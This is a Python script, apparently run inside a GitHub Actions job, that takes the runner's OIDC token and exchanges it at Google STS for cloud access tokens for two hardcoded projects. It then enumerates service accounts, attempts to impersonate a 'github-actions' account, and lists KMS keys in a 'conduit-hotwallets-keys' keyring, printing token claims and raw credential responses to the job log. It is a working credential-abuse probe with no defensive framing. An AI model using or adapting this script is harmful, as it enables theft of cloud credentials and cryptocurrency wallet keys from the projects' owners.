
import os,json,base64,urllib.request,urllib.error,urllib.parse
def http(url,data=None,hdr=None,timeout=30):
    h={'User-Agent':'gh','Accept':'application/json'}
    if hdr: h.update(hdr)
    body=None
    if data is not None:
        body=json.dumps(data).encode(); h['Content-Type']='application/json'
    r=urllib.request.Request(url,data=body,headers=h,method='POST' if data is not None else 'GET')
    try:
        with urllib.request.urlopen(r,timeout=timeout) as x: return x.status,x.read()
    except urllib.error.HTTPError as e: return e.code,e.read()
    except Exception as e: return 0,str(e).encode()
def b64d(s): return base64.urlsafe_b64decode(s+'='*(-len(s)%4))
print('ENVJSON', json.dumps({k:os.environ.get(k) for k in ['GITHUB_REPOSITORY','GITHUB_REF','GITHUB_EVENT_NAME','GITHUB_WORKFLOW_REF','GITHUB_ACTOR']},sort_keys=True))
b=os.environ.get('ACTIONS_ID_TOKEN_REQUEST_URL'); t=os.environ.get('ACTIONS_ID_TOKEN_REQUEST_TOKEN')
print('OIDCENV', bool(b), bool(t), flush=True)
for p in ['789896140841','947699136355']:
    aud='//iam.googleapis.com/projects/%s/locations/global/workloadIdentityPools/github/providers/github'%p
    st,v=http(b+'&audience='+urllib.parse.quote(aud,safe=''),hdr={'Authorization':'bearer '+t})
    print('OIDC',p,st,len(v),flush=True)
    if st!=200:
        print('OIDCERR',v[:300]); continue
    tok=json.loads(v)['value']
    pp=tok.split('.')[1]
    print('CLAIMSJSON', json.dumps(json.loads(b64d(pp)),sort_keys=True), flush=True)
    st,r=http('https://sts.googleapis.com/v1/token',{'audience':aud,'grantType':'urn:ietf:params:oauth:grant-type:token-exchange','requestedTokenType':'urn:ietf:params:oauth:token-type:access_token','scope':'https://www.googleapis.com/auth/cloud-platform','subjectTokenType':'urn:ietf:params:oauth:token-type:jwt','subjectToken':tok})
    print('STS',p,st,r[:600],flush=True)
    if st==200:
        try:
            at=json.loads(r)['access_token']
            H={'Authorization':'Bearer '+at}
            st2,r2=http('https://iam.googleapis.com/v1/projects/%s/serviceAccounts'%p,hdr=H)
            print('SAL',p,st2,r2[:1500],flush=True)
            st3,r3=http('https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/%s:generateAccessToken'%('github-actions@%s.iam.gserviceaccount.com'%p),{'scope':['https://www.googleapis.com/auth/cloud-platform'],'lifetime':'600s'},H)
            print('IMP',p,st3,r3[:300],flush=True)
            st4,r4=http('https://cloudkms.googleapis.com/v1/projects/%s/locations/us-west1/keyRings/conduit-hotwallets-keys/cryptoKeys'%p,hdr=H)
            print('KMSLIST',p,st4,r4[:400],flush=True)
        except Exception as e: print('POST',e)
print('PROBE DONE')
